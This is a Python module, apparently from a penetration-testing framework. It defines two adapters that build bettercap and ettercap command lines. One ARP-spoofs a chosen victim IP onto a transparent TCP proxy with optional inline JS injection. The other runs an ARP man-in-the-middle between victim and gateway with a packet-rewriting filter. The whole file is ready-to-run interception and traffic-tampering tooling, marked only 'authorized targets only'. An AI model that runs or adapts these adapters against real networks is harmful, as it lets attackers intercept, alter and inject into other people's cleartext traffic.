"""TCP/IP hijacking adapters — transparent proxy MITM (restores the 'Proxy' capability)."""
from __future__ import annotations
import os

from core.base import Adapter, Param, Command

DATA = os.environ.get("ZEDX_DATA", "/data")


def _resolve(path: str) -> str:
    """Absolute paths pass through; a bare name is resolved under DATA."""
    return path if os.path.isabs(path) else os.path.join(DATA, path)


class TcpHijack(Adapter):
    """Insert bettercap's TCP proxy between a victim and an upstream service, then ARP-spoof
    the victim onto it. An optional JS script can inject or rewrite traffic inline — which
    only works on cleartext (unencrypted) connections."""
    key = "hijack.tcp"
    name = "TCP Hijack (bettercap proxy)"
    category = "MITM"
    description = ("Transparent TCP proxy + ARP spoof via bettercap; an optional JS script "
                   "rewrites/injects payloads inline (cleartext connections only) (authorized targets only)")
    tool = "bettercap"
    needs_interface = False
    needs_monitor = False
    needs_root = True
    dangerous = True

    def params(self):
        return [
            Param("iface_lan", "LAN interface", default="eth0",
                  placeholder="eth0 (wired / managed wlan, NOT a monitor iface)"),
            Param("target", "Victim IP", required=True, placeholder="192.168.1.50"),
            Param("upstream_host", "Upstream host", required=True, placeholder="192.168.1.1 or example.com"),
            Param("upstream_port", "Upstream port", "number", default=80),
            Param("inject_script", "Inject script (.js)", "file",
                  placeholder="optional — cleartext rewrite/inject", help="Path to a bettercap tcp.proxy JS script."),
        ]

    def build(self, p, iface):
        lan = p.get("iface_lan") or "eth0"
        target = self._req(p, "target")
        upstream = self._req(p, "upstream_host")
        port = str(p.get("upstream_port") or 80)
        stmts = [
            "set arp.spoof.targets %s" % target,
            "set arp.spoof.internal true",
            "set tcp.proxy.address 0.0.0.0",
            "set tcp.proxy.port %s" % port,
            "set tcp.proxy.tunnel_address %s" % upstream,
            "set tcp.proxy.tunnel_port %s" % port,
        ]
        if p.get("inject_script"):
            stmts.append("set tcp.proxy.script %s" % _resolve(p["inject_script"]))
        stmts += ["tcp.proxy on", "arp.spoof on"]
        argv = ["bettercap", "-iface", lan, "-eval", "; ".join(stmts)]
        return Command(argv=argv, needs_root=True)

    def parse(self, line):
        s = line.strip()
        if "tcp.proxy" in s or "arp.spoof" in s:
            return {"type": "proxy", "line": s}
        return None


class EttercapHijack(Adapter):
    """Full-duplex ARP MITM with ettercap, applying a compiled content filter (.ef) that can
    drop or rewrite packets inline. Inline rewriting works on cleartext traffic only."""
    key = "hijack.ettercap"
    name = "Ettercap Filter Hijack"
    category = "MITM"
    description = ("Ettercap ARP MITM applying a compiled .ef content filter to drop/rewrite "
                   "packets inline (cleartext connections only) (authorized targets only)")
    tool = "ettercap"
    needs_interface = False
    needs_monitor = False
    needs_root = True
    dangerous = True

    def params(self):
        return [
            Param("iface_lan", "LAN interface", default="eth0",
                  placeholder="eth0 (wired / managed wlan, NOT a monitor iface)"),
            Param("target", "Victim IP", required=True, placeholder="192.168.1.50"),
            Param("gateway", "Gateway IP", required=True, placeholder="192.168.1.1"),
            Param("filter_file", "Content filter (.ef)", "file", required=True,
                  placeholder="rewrite.ef", help="Compiled ettercap filter (etterfilter). Bare name resolves under DATA."),
        ]

    def build(self, p, iface):
        lan = p.get("iface_lan") or "eth0"
        target = self._req(p, "target")
        gateway = self._req(p, "gateway")
        ef = _resolve(self._req(p, "filter_file"))
        argv = ["ettercap", "-T", "-q", "-i", lan, "-F", ef,
                "-M", "arp:remote", "/%s//" % target, "/%s//" % gateway]
        return Command(argv=argv, needs_root=True)

    def parse(self, line):
        s = line.strip()
        if s.startswith("FILTER:") or "content filtering" in s.lower():
            return {"type": "filter", "line": s}
        return None
